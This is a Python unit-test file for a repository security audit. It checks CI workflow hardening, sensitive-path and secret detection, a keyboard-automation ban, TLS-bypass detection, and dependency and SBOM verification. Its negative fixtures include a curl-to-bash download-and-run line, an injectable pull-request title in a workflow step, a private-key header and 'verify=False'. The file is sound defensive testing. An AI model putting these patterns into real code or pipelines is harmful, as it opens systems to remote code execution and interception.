#!/usr/bin/env python3
"""Negative and positive scenarios for the retained source security gate."""
from __future__ import annotations

import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch
import audit_retained_security as audit

PIN = "a" * 40
GOOD = "permissions: contents: read\nruns-on: ubuntu-24.04\nuses: actions/checkout@" + PIN + "\npersist-credentials: false\n"


class WorkflowSecurityTests(unittest.TestCase):
    def test_pinned_read_only_workflow(self):
        audit.audit_workflow_text("fixture.yml", GOOD)

    def test_reject_unsafe_workflow_variants(self):
        cases = {
            "missing_permissions": GOOD.replace("permissions:", "other:"),
            "privileged_trigger": GOOD + "\npull_request_target:\n",
            "mutable_action": GOOD.replace(PIN, "v7"),
            "persisted_credentials": GOOD.replace("false", "true"),
            "floating_runner": GOOD.replace("ubuntu-24.04", "ubuntu-latest"),
            "untrusted_metadata": GOOD + "\nrun: echo " + "$" + "{{ github.event.pull_request.title }}\n",
            "download_pipe": GOOD + "\nrun: curl https://example.invalid/script | bash\n",
        }
        for name, text in cases.items():
            with self.subTest(name=name), self.assertRaises(SystemExit):
                audit.audit_workflow_text("fixture.yml", text)


class PathAndRuntimeSecurityTests(unittest.TestCase):
    def test_safe_tracked_text(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            (root / "safe.txt").write_text("ordinary text\n", encoding="utf-8")
            with patch.object(audit, "ROOT", root):
                audit.audit_tracked_paths(["safe.txt"])

    def test_reject_sensitive_and_generated_paths(self):
        for name in ("example.pem", "output.zip", "build/test.py", "../outside.txt"):
            with self.subTest(name=name), self.assertRaises(SystemExit):
                audit.audit_tracked_paths([name])

    def test_reject_secret_marker_without_real_secret(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            (root / "fixture.txt").write_text("-----BEGIN " + "PRIVATE KEY-----\n", encoding="utf-8")
            with patch.object(audit, "ROOT", root), self.assertRaises(SystemExit):
                audit.audit_tracked_paths(["fixture.txt"])

    def test_reject_process_automation_boundary(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            name = "companion/source/app/keystonelens_companion/fixture.py"
            p = root / name
            p.parent.mkdir(parents=True)
            p.write_text("Send" + "Input()\n", encoding="utf-8")
            with patch.object(audit, "ROOT", root), self.assertRaises(SystemExit):
                audit.validate_companion_observation_boundary([name])

    def test_reject_runtime_tls_bypass(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            app = root / "app/keystonelens_companion"
            app.mkdir(parents=True)
            (app / "fixture.py").write_text("client.get(url, verify=False)\n", encoding="utf-8")
            with patch.object(audit, "SOURCE_ROOT", root), patch.object(audit, "APP_ROOT", app), patch.object(audit, "PORTABLE_LAUNCHER", root / "not-present.py"), self.assertRaises(SystemExit):
                audit.audit_companion_runtime()


class DependencyAuditTests(unittest.TestCase):
    def test_complete_zero_match_response(self):
        from audit_locked_dependencies import evaluate, locked_queries
        queries = locked_queries()
        self.assertEqual(evaluate(queries, {"results": [{} for _ in queries]})["matches"], 0)

    def test_known_match_is_reported(self):
        from audit_locked_dependencies import evaluate
        queries = [{"package": {"name": "fixture", "ecosystem": "PyPI"}, "version": "1.0"}]
        result = evaluate(queries, {"results": [{"vulns": [{"id": "OSV-FIXTURE"}]}]})
        self.assertEqual(result["matches"], 1)

    def test_incomplete_malformed_responses_are_rejected(self):
        from audit_locked_dependencies import evaluate
        queries = [{"package": {"name": "fixture"}, "version": "1.0"}]
        for result in ({}, {"results": []}, {"results": [{"next_page_token": "next"}]}, {"results": [{"vulns": [{}]}]}, {"results": [{"unexpected": "error"}]}):
            with self.subTest(result=result), self.assertRaises(ValueError):
                evaluate(queries, result)


class RuntimeBomTests(unittest.TestCase):
    def test_exact_installed_lock_parity(self):
        from verify_runtime_sbom import verify_installed
        verify_installed({"package": "1.0"}, {"package": ("1.0", "a" * 64)})

    def test_missing_extra_and_wrong_version_rejected(self):
        from verify_runtime_sbom import verify_installed
        pins = {"package": ("1.0", "a" * 64)}
        for installed in ({}, {"package": "2.0"}, {"package": "1.0", "extra": "1"}):
            with self.subTest(installed=installed), self.assertRaises(ValueError):
                verify_installed(installed, pins)


if __name__ == "__main__":
    unittest.main(verbosity=2)
